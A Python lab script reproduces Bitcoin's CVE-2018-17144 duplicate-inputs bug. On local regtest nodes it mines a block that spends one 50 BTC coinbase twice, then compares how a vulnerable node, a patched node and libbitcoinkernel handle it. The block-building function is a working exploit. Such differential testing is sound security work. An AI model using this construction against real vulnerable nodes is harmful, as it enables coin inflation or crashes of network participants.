#!/usr/bin/env python3
"""
================================================================================
LIVE DIFFERENTIAL CONSENSUS LAB: CVE-2018-17144 (DUPLICATE INPUTS INFLATION)
================================================================================
Pits three real Bitcoin consensus engines against the EXACT SAME regtest chain
and mined exploit block (Block #102):

  1. Bitcoin Core v0.16.2 (vulnerable; built declaratively via Nix flake)
  2. Bitcoin Core v0.16.3 (patched;    built declaratively via Nix flake)
  3. libbitcoinkernel     (C++20 next-gen consensus engine via py-bitcoinkernel)

Exploit mechanics (Block #102):
  - Blocks #1..#101 pay 50 BTC coinbases to an anyone-can-spend P2SH output
    (redeemScript = OP_TRUE).
  - Block #102 includes a transaction with TWO identical inputs referencing
    Block #1's 50 BTC coinbase outpoint, creating a single 99.9999 BTC output
    (+50 BTC minted out of thin air).
  - All three engines receive the exact same Blocks #1..#101, then Block #102.

Everything runs inside an isolated temporary directory under .tmp_lab/ inside
the repository and is cleaned up automatically (never touches ~/.bitcoin or
system files).
================================================================================
"""

import argparse
import base64
import hashlib
import json
import os
import shutil
import struct
import subprocess
import tempfile
import time
import urllib.error
import urllib.request
import pbk
from pbk import (
    Block,
    BlockCheckFlags,
    ChainParameters,
    ChainType,
    ValidationMode,
    load_chainman,
)

BASE_DIR = os.path.dirname(os.path.abspath(__file__))

# Anyone-can-spend P2SH redeemScript: OP_TRUE (0x51)
# HASH160(0x51) = ripemd160(sha256(b"\x51"))
REDEEM_SCRIPT = b"\x51"
REGTEST_BITS = 0x207FFFFF


def dsha256(b: bytes) -> bytes:
    return hashlib.sha256(hashlib.sha256(b).digest()).digest()


def hash160(b: bytes) -> bytes:
    h = hashlib.new("ripemd160")
    h.update(hashlib.sha256(b).digest())
    return h.digest()


def encode_varint(n: int) -> bytes:
    if n < 0xFD:
        return struct.pack("<B", n)
    if n <= 0xFFFF:
        return b"\xfd" + struct.pack("<H", n)
    if n <= 0xFFFFFFFF:
        return b"\xfe" + struct.pack("<I", n)
    return b"\xff" + struct.pack("<Q", n)


def base58check_encode(version_byte: bytes, payload: bytes) -> str:
    alphabet = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
    data = version_byte + payload
    checksum = dsha256(data)[:4]
    num = int.from_bytes(data + checksum, "big")
    out = []
    while num > 0:
        num, rem = divmod(num, 58)
        out.append(alphabet[rem])
    for byte in data + checksum:
        if byte == 0:
            out.append("1")
        else:
            break
    return "".join(reversed(out))


def encode_bip34_height(height: int) -> bytes:
    """Minimal CScriptNum push for BIP-34 coinbase height."""
    if height == 0:
        return b"\x00"
    if 1 <= height <= 16:
        # Note: BIP-34 uses minimal push bytes, e.g. 0x01 <byte>
        return bytes([1, height])
    # Little-endian signed representation
    b = []
    n = height
    while n > 0:
        b.append(n & 0xFF)
        n >>= 8
    if b[-1] & 0x80:
        b.append(0x00)
    return bytes([len(b)]) + bytes(b)


def bits_to_target(bits: int) -> int:
    exp = bits >> 24
    mant = bits & 0x007FFFFF
    if exp <= 3:
        return mant >> (8 * (3 - exp))
    return mant << (8 * (exp - 3))


def merkle_root(tx_hashes: list[bytes]) -> bytes:
    level = list(tx_hashes)
    while len(level) > 1:
        if len(level) % 2 == 1:
            level.append(level[-1])
        nxt = []
        for i in range(0, len(level), 2):
            nxt.append(dsha256(level[i] + level[i + 1]))
        level = nxt
    return level[0]


def resolve_nix_bitcoind(flake_attr: str) -> str:
    """Resolves the bitcoind binary path from the local Nix flake."""
    out = subprocess.check_output(
        [
            "nix",
            "--extra-experimental-features",
            "nix-command flakes",
            "build",
            f"{BASE_DIR}#{flake_attr}",
            "--no-link",
            "--print-out-paths",
        ],
        text=True,
    ).strip()
    binary = os.path.join(out.splitlines()[-1], "bin", "bitcoind")
    if not os.path.isfile(binary):
        raise FileNotFoundError(f"bitcoind not found at {binary}")
    return binary


class RPCClient:
    def __init__(self, port: int, user: str = "lab", password: str = "lab"):
        self.url = f"http://127.0.0.1:{port}/"
        token = base64.b64encode(f"{user}:{password}".encode()).decode()
        self.headers = {
            "Authorization": f"Basic {token}",
            "Content-Type": "application/json",
        }

    def call(self, method: str, params=None):
        payload = json.dumps(
            {"jsonrpc": "1.0", "id": "lab", "method": method, "params": params or []}
        ).encode()
        req = urllib.request.Request(self.url, data=payload, headers=self.headers)
        try:
            with urllib.request.urlopen(req, timeout=15) as resp:
                data = json.loads(resp.read().decode())
                if data.get("error") is not None:
                    raise RuntimeError(f"RPC error ({method}): {data['error']}")
                return data["result"]
        except urllib.error.HTTPError as e:
            body = e.read().decode(errors="replace")
            try:
                err = json.loads(body).get("error")
            except Exception:
                err = body
            raise RuntimeError(f"RPC HTTP {e.code} ({method}): {err}")


class ManagedBitcoind:
    def __init__(self, name: str, binary: str, datadir: str, rpcport: int):
        self.name = name
        self.binary = binary
        self.datadir = datadir
        self.rpcport = rpcport
        self.proc = None
        self.rpc = RPCClient(rpcport)

    def start(self):
        os.makedirs(self.datadir, exist_ok=True)
        cmd = [
            self.binary,
            "-regtest",
            f"-datadir={self.datadir}",
            "-server=1",
            "-listen=0",
            "-noconnect",
            "-rpcuser=lab",
            "-rpcpassword=lab",
            f"-rpcport={self.rpcport}",
            "-fallbackfee=0.0001",
        ]
        self.proc = subprocess.Popen(
            cmd,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.PIPE,
        )
        # Wait for RPC ready
        deadline = time.time() + 20.0
        while time.time() < deadline:
            if self.proc.poll() is not None:
                err = self.proc.stderr.read().decode(errors="replace")
                raise RuntimeError(f"{self.name} exited early ({self.proc.returncode}): {err}")
            try:
                info = self.rpc.call("getblockchaininfo")
                if info.get("chain") == "regtest":
                    return info
            except Exception:
                time.sleep(0.1)
        raise TimeoutError(f"Timed out waiting for {self.name} RPC on port {self.rpcport}")

    def is_alive(self) -> bool:
        return self.proc is not None and self.proc.poll() is None

    def stop(self):
        if self.proc is None:
            return
        if self.proc.poll() is None:
            try:
                self.rpc.call("stop")
                self.proc.wait(timeout=10)
            except Exception:
                self.proc.kill()
                self.proc.wait(timeout=5)


def build_cve_2018_17144_block(
    prev_block_hash_hex: str,
    prev_time: int,
    height: int,
    spend_txid_hex: str,
    p2sh_script_pubkey: bytes,
) -> tuple[bytes, str, str]:
    """
    Constructs and mines a valid regtest Block #102 containing a transaction
    that spends the same 50 BTC UTXO twice to create a 99.9999 BTC output.
    """
    # 1. Coinbase TX for height 102 (50 BTC reward + 0.0001 BTC fee)
    cb_scriptsig = encode_bip34_height(height) + b"\x04lab!"
    coinbase_tx = (
        struct.pack("<I", 2)
        + b"\x01"
        + b"\x00" * 32
        + struct.pack("<I", 0xFFFFFFFF)
        + encode_varint(len(cb_scriptsig))
        + cb_scriptsig
        + struct.pack("<I", 0xFFFFFFFF)
        + b"\x01"
        + struct.pack("<Q", 50_0001_0000)
        + encode_varint(len(p2sh_script_pubkey))
        + p2sh_script_pubkey
        + struct.pack("<I", 0)
    )

    # 2. Exploit TX: TWO IDENTICAL inputs referencing spend_txid_hex:0
    #    scriptSig pushes redeemScript (OP_TRUE = 0x51): <len=1><0x51>
    spend_scriptsig = bytes([len(REDEEM_SCRIPT)]) + REDEEM_SCRIPT
    prev_txid_le = bytes.fromhex(spend_txid_hex)[::-1]
    dup_input = (
        prev_txid_le
        + struct.pack("<I", 0)
        + encode_varint(len(spend_scriptsig))
        + spend_scriptsig
        + struct.pack("<I", 0xFFFFFFFF)
    )
    inflated_output_sats = 99_9999_0000  # 99.9999 BTC from a single 50 BTC UTXO!
    exploit_tx = (
        struct.pack("<I", 2)
        + b"\x02"  # 2 inputs (exact duplicates!)
        + dup_input
        + dup_input
        + b"\x01"
        + struct.pack("<Q", inflated_output_sats)
        + encode_varint(len(p2sh_script_pubkey))
        + p2sh_script_pubkey
        + struct.pack("<I", 0)
    )

    cb_hash = dsha256(coinbase_tx)
    exp_hash = dsha256(exploit_tx)
    mroot = merkle_root([cb_hash, exp_hash])

    prev_hash_le = bytes.fromhex(prev_block_hash_hex)[::-1]
    blk_time = prev_time + 10
    target = bits_to_target(REGTEST_BITS)

    nonce = 0
    while True:
        header = (
            struct.pack("<I", 0x20000000)
            + prev_hash_le
            + mroot
            + struct.pack("<III", blk_time, REGTEST_BITS, nonce)
        )
        h_int = int.from_bytes(dsha256(header), "little")
        if h_int <= target:
            blk_hash_hex = dsha256(header)[::-1].hex()
            raw_block = header + encode_varint(2) + coinbase_tx + exploit_tx
            return raw_block, blk_hash_hex, exp_hash[::-1].hex()
        nonce += 1


def run_differential_lab(v0162_bin: str, v0163_bin: str, report_path: str | None):
    print("=" * 80)
    print("LIVE DIFFERENTIAL CONSENSUS LAB: CVE-2018-17144 (DUPLICATE INPUTS INFLATION)")
    print("=" * 80)

    tmp_root = os.path.join(BASE_DIR, ".tmp_lab")
    os.makedirs(tmp_root, exist_ok=True)
    workdir = tempfile.mkdtemp(prefix="cve_2018_17144_", dir=tmp_root)

    node_162 = ManagedBitcoind("bitcoind-v0.16.2", v0162_bin, os.path.join(workdir, "node_162"), 18443)
    node_163 = ManagedBitcoind("bitcoind-v0.16.3", v0163_bin, os.path.join(workdir, "node_163"), 18543)
    kernel_dir = os.path.join(workdir, "kernel_regtest")
    os.makedirs(kernel_dir, exist_ok=True)

    try:
        print("[1/4] Starting isolated regtest engines...")
        node_162.start()
        node_163.start()
        chainman = load_chainman(kernel_dir, chain_type=ChainType.REGTEST)
        print("      [OK] bitcoind v0.16.2, bitcoind v0.16.3, and libbitcoinkernel (REGTEST) online.")

        # Build anyone-can-spend P2SH address for regtest (version byte 0xc4 -> '2...')
        script_hash = hash160(REDEEM_SCRIPT)
        p2sh_addr = base58check_encode(b"\xc4", script_hash)
        p2sh_spk = b"\xa9\x14" + script_hash + b"\x87"

        print(f"[2/4] Mining 101 identical regtest blocks to P2SH(OP_TRUE) address {p2sh_addr}...")
        block_hashes = node_163.rpc.call("generatetoaddress", [101, p2sh_addr])
        assert len(block_hashes) == 101

        # Replicate all 101 blocks identically into v0.16.2 and libbitcoinkernel
        for h_hex in block_hashes:
            raw_hex = node_163.rpc.call("getblock", [h_hex, 0])
            res_162 = node_162.rpc.call("submitblock", [raw_hex])
            assert res_162 is None, f"Unexpected v0.16.2 submitblock result on setup: {res_162}"
            chainman.process_block(Block(bytes.fromhex(raw_hex)))

        h162_pre = node_162.rpc.call("getblockcount")
        h163_pre = node_163.rpc.call("getblockcount")
        hkern_pre = chainman.best_entry.height
        assert h162_pre == h163_pre == hkern_pre == 101
        print(f"      [OK] All 3 engines synchronized at identical tip height #{hkern_pre} ({block_hashes[-1][:20]}...).")

        # Fetch Block #1 coinbase txid and Block #101 timestamp
        blk1_json = node_163.rpc.call("getblock", [block_hashes[0], 1])
        blk101_json = node_163.rpc.call("getblock", [block_hashes[-1], 1])
        coinbase_1_txid = blk1_json["tx"][0]

        print(f"[3/4] Mining Block #102 (CVE-2018-17144 Exploit: 2x {coinbase_1_txid[:16]}...:0 -> 99.9999 BTC)...")
        raw_exploit_block, exploit_blk_hash, exploit_txid = build_cve_2018_17144_block(
            prev_block_hash_hex=block_hashes[-1],
            prev_time=blk101_json["time"],
            height=102,
            spend_txid_hex=coinbase_1_txid,
            p2sh_script_pubkey=p2sh_spk,
        )
        raw_exploit_hex = raw_exploit_block.hex()
        print(f"      Exploit Block #102 Hash : {exploit_blk_hash}")
        print(f"      Exploit TXID            : {exploit_txid}")

        print("[4/4] Submitting IDENTICAL Block #102 to all 3 consensus engines...")

        # Engine A: bitcoind v0.16.2 (VULNERABLE)
        t0 = time.perf_counter()
        try:
            res_162 = node_162.rpc.call("submitblock", [raw_exploit_hex])
            t_162_ms = (time.perf_counter() - t0) * 1000.0
            height_162 = node_162.rpc.call("getblockcount")
            txout_162 = node_162.rpc.call("gettxout", [exploit_txid, 0])
            verdict_162 = {
                "engine": "bitcoind v0.16.2",
                "submitblock_result": res_162,
                "accepted_exploit_block": (res_162 is None and height_162 == 102),
                "post_height": height_162,
                "inflated_utxo_btc": txout_162["value"] if txout_162 else 0.0,
                "crashed": False,
                "elapsed_ms": round(t_162_ms, 3),
            }
        except Exception as e:
            t_162_ms = (time.perf_counter() - t0) * 1000.0
            time.sleep(0.3)
            verdict_162 = {
                "engine": "bitcoind v0.16.2",
                "submitblock_result": str(e),
                "accepted_exploit_block": False,
                "post_height": None if not node_162.is_alive() else node_162.rpc.call("getblockcount"),
                "inflated_utxo_btc": 0.0,
                "crashed": not node_162.is_alive(),
                "elapsed_ms": round(t_162_ms, 3),
            }

        # Engine B: bitcoind v0.16.3 (PATCHED)
        t0 = time.perf_counter()
        res_163 = node_163.rpc.call("submitblock", [raw_exploit_hex])
        t_163_ms = (time.perf_counter() - t0) * 1000.0
        height_163 = node_163.rpc.call("getblockcount")
        verdict_163 = {
            "engine": "bitcoind v0.16.3",
            "submitblock_result": res_163,
            "accepted_exploit_block": (res_163 is None and height_163 == 102),
            "post_height": height_163,
            "inflated_utxo_btc": 0.0,
            "crashed": False,
            "elapsed_ms": round(t_163_ms, 3),
        }

        # Engine C: libbitcoinkernel (C++20)
        t0 = time.perf_counter()
        blk_obj = Block(raw_exploit_block)
        chk_state = blk_obj.check(ChainParameters(ChainType.REGTEST).consensus_params, BlockCheckFlags.ALL)
        try:
            chainman.process_block(blk_obj)
        except Exception:
            pass
        t_kern_ms = (time.perf_counter() - t0) * 1000.0
        height_kern = chainman.best_entry.height
        verdict_kern = {
            "engine": "libbitcoinkernel (C++20)",
            "check_mode": chk_state.validation_mode.name,
            "check_result": chk_state.block_validation_result.name,
            "accepted_exploit_block": (height_kern == 102),
            "post_height": height_kern,
            "inflated_utxo_btc": 0.0,
            "crashed": False,
            "elapsed_ms": round(t_kern_ms, 3),
        }

        print("\n" + "=" * 80)
        print("DIFFERENTIAL CONSENSUS VERDICT (BLOCK #102 - CVE-2018-17144)")
        print("=" * 80)
        print(f"  * bitcoind v0.16.2       : accepted={verdict_162['accepted_exploit_block']} | height={verdict_162['post_height']} | inflated_utxo={verdict_162['inflated_utxo_btc']} BTC | crashed={verdict_162['crashed']} | result={verdict_162['submitblock_result']} ({verdict_162['elapsed_ms']} ms)")
        print(f"  * bitcoind v0.16.3       : accepted={verdict_163['accepted_exploit_block']} | height={verdict_163['post_height']} | result={verdict_163['submitblock_result']} ({verdict_163['elapsed_ms']} ms)")
        print(f"  * libbitcoinkernel C++20 : accepted={verdict_kern['accepted_exploit_block']} | height={verdict_kern['post_height']} | mode={verdict_kern['check_mode']}/{verdict_kern['check_result']} ({verdict_kern['elapsed_ms']} ms)")
        print("=" * 80)

        # Core differential assertions:
        # 1. Patched v0.16.3 MUST reject with bad-txns-inputs-duplicate
        assert verdict_163["accepted_exploit_block"] is False
        assert verdict_163["submitblock_result"] == "bad-txns-inputs-duplicate"
        assert verdict_163["post_height"] == 101
        # 2. libbitcoinkernel MUST reject as INVALID / CONSENSUS and stay at height 101
        assert verdict_kern["accepted_exploit_block"] is False
        assert verdict_kern["check_mode"] == "INVALID"
        assert verdict_kern["post_height"] == 101
        # 3. Vulnerable v0.16.2 MUST diverge (either accepting the 99.9999 BTC inflation block or crashing!)
        assert verdict_162["accepted_exploit_block"] is True or verdict_162["crashed"] is True, (
            "Expected v0.16.2 to diverge (accept inflation block or crash)!"
        )

        report = {
            "incident": "CVE-2018-17144",
            "exploit_block_height": 102,
            "exploit_block_hash": exploit_blk_hash,
            "exploit_txid": exploit_txid,
            "source_utxo": f"{coinbase_1_txid}:0 (50.0 BTC)",
            "attempted_output_btc": 99.9999,
            "verdicts": [verdict_162, verdict_163, verdict_kern],
        }
        if report_path:
            with open(report_path, "w") as f:
                json.dump(report, f, indent=2)
            print(f"\nReport saved to: {report_path}")
        return report
    finally:
        node_162.stop()
        node_163.stop()
        shutil.rmtree(workdir, ignore_errors=True)
        # Remove empty .tmp_lab parent if empty
        try:
            os.rmdir(tmp_root)
        except OSError:
            pass


def main():
    parser = argparse.ArgumentParser(
        description="Live differential consensus lab for CVE-2018-17144 (v0.16.2 vs v0.16.3 vs libbitcoinkernel)."
    )
    parser.add_argument("--v0162-bin", default=None, help="Path to bitcoind v0.16.2 binary (auto-resolved via Nix if omitted).")
    parser.add_argument("--v0163-bin", default=None, help="Path to bitcoind v0.16.3 binary (auto-resolved via Nix if omitted).")
    parser.add_argument(
        "--report",
        default=os.path.join(BASE_DIR, "cve_2018_17144_differential_report.json"),
        help="Path to write JSON differential verdict report.",
    )
    args = parser.parse_args()

    v0162 = args.v0162_bin or resolve_nix_bitcoind("bitcoind-v0_16_2")
    v0163 = args.v0163_bin or resolve_nix_bitcoind("bitcoind-v0_16_3")
    run_differential_lab(v0162, v0163, args.report)


if __name__ == "__main__":
    main()
